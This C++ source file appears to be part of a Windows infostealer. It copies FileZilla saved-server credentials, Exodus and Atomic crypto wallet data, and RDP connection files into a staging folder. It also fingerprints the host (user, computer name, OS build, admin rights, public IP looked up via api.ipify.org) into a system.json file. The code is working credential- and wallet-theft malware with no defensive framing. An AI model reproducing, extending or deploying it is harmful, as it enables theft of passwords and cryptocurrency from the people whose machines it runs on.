#include "collector.hpp"

// ---------- extras / system ----------

void copy_extra(const fs::path& stage) {
    std::vector<std::pair<std::string, fs::path>> targets;
    // telegram + steam moved to dedicated bounded collectors (telegram.cpp,
    // steam.cpp) — the raw recursive copy here pulled the whole user_data cache
    targets.push_back({"filezilla", ROAM / "FileZilla" / "recentservers.xml"});
    targets.push_back({"exodus", ROAM / "Exodus"});
    targets.push_back({"atomic", ROAM / "atomic" / "Local Storage" / "leveldb"});
    targets.push_back({"rdp", fs::path(env_or("USERPROFILE", "")) / "Desktop"});
    targets.push_back({"rdp", fs::path(env_or("USERPROFILE", "")) / "Downloads"});
    std::error_code ec;
    for (const auto& [category, source] : targets) {
        if (!fs::exists(source, ec)) continue;
        fs::path dest = stage / "extra" / category;
        try {
            if (category == "rdp") {
                for (fs::directory_iterator it(source, ec), end; it != end && !ec; it.increment(ec))
                    if (it->path().extension() == ".rdp") {
                        fs::create_directories(dest, ec);
                        fs::copy_file(it->path(), dest / it->path().filename(), fs::copy_options::overwrite_existing, ec);
                    }
            } else if (fs::is_directory(source, ec)) {
                fs::create_directories(dest / source.filename(), ec);
                fs::copy(source, dest / source.filename(), fs::copy_options::recursive | fs::copy_options::overwrite_existing, ec);
            } else if (fs::is_regular_file(source, ec) && fs::file_size(source, ec) < 8 * 1024 * 1024) {
                fs::create_directories(dest, ec);
                fs::copy_file(source, dest / source.filename(), fs::copy_options::overwrite_existing, ec);
            }
        } catch (const std::exception& e) { failmsg("extra/" + category + ": " + e.what()); }
    }
}

static std::string reg_string(HKEY key, const wchar_t* name) {
    wchar_t buf[256]{};
    DWORD n = sizeof(buf);
    if (RegQueryValueExW(key, name, nullptr, nullptr, (BYTE*)buf, &n) != ERROR_SUCCESS) return "";
    return wstr_to_utf8(std::wstring(buf));
}

static DWORD reg_dword(HKEY key, const wchar_t* name, DWORD fallback) {
    DWORD value = 0, n = sizeof(value);
    if (RegQueryValueExW(key, name, nullptr, nullptr, (BYTE*)&value, &n) == ERROR_SUCCESS) return value;
    std::string text = reg_string(key, name);
    if (text.empty()) return fallback;
    try { return (DWORD)std::stoul(text); } catch (...) { return fallback; }
}

std::string platform_string() {
    HKEY key = nullptr;
    if (RegOpenKeyW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", &key) != ERROR_SUCCESS)
        return "Windows";
    DWORD major = reg_dword(key, L"CurrentMajorVersionNumber", 10);
    DWORD minor = reg_dword(key, L"CurrentMinorVersionNumber", 0);
    DWORD build = reg_dword(key, L"CurrentBuildNumber", 0);
    std::string release = build >= 22000 ? "11" : std::to_string(major);
    std::string csd = reg_string(key, L"CSDVersion");
    size_t sp = csd.find("Service Pack ");
    if (sp != std::string::npos) csd = "SP" + csd.substr(sp + 13);
    if (csd.empty()) csd = "SP0";
    RegCloseKey(key);
    return "Windows-" + release + "-" + std::to_string(major) + "." + std::to_string(minor) + "." +
           std::to_string(build) + "-" + csd;
}

// one HTTPS GET to an IP echo — bounded, short timeout, fail to "-"
static std::string public_ip() {
    HINTERNET ses = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!ses) return "-";
    HINTERNET con = WinHttpConnect(ses, L"api.ipify.org", INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!con) { WinHttpCloseHandle(ses); return "-"; }
    HINTERNET req = WinHttpOpenRequest(con, L"GET", L"/", nullptr, WINHTTP_NO_REFERER,
                                       WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    if (!req) { WinHttpCloseHandle(con); WinHttpCloseHandle(ses); return "-"; }
    std::string out = "-";
    if (WinHttpSendRequest(req, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0) &&
        WinHttpReceiveResponse(req, nullptr)) {
        char buf[128]{};
        DWORD got = 0, total = 0;
        while (total < sizeof(buf) - 1 &&
               WinHttpReadData(req, buf + total, sizeof(buf) - 1 - total, &got) && got > 0)
            total += got;
        buf[total] = '\0';
        std::string ip(buf);
        // keep digits and dots only — the echo returns a bare IPv4/IPv6
        std::string clean;
        for (char c : ip)
            if ((c >= '0' && c <= '9') || c == '.' || c == ':' || (c >= 'a' && c <= 'f'))
                clean += c;
        if (clean.size() >= 7 && clean.size() <= 45) out = clean;
    }
    WinHttpCloseHandle(req);
    WinHttpCloseHandle(con);
    WinHttpCloseHandle(ses);
    return out;
}

void system_info(const fs::path& stage) {
    wchar_t buf[4096]{};
    DWORD n = sizeof(buf);
    std::string computer, user;
    if (GetComputerNameW(buf, &n)) computer.assign(wstr_to_utf8(std::wstring(buf)));
    n = sizeof(buf);
    if (GetUserNameW(buf, &n)) user.assign(wstr_to_utf8(std::wstring(buf)));
    std::string arch = env_or("PROCESSOR_ARCHITECTURE", "AMD64");
    for (char& c : arch) c = (char)std::toupper((unsigned char)c);
    std::vector<std::vector<std::string>> rows = {
        {"computer", computer},
        {"user", user},
        {"os", platform_string()},
        {"arch", arch},
        {"admin", is_admin() ? "yes" : "no"},
        {"ip", public_ip()},
        {"exe", BASE.string()},
        {"time", now_string("%Y-%m-%d %H:%M:%S")},
        {"user_data", LOCAL.string()},
        {"appdata", ROAM.string()},
    };
    write_json_table(stage / "system.json", {"key", "value"}, rows);
}
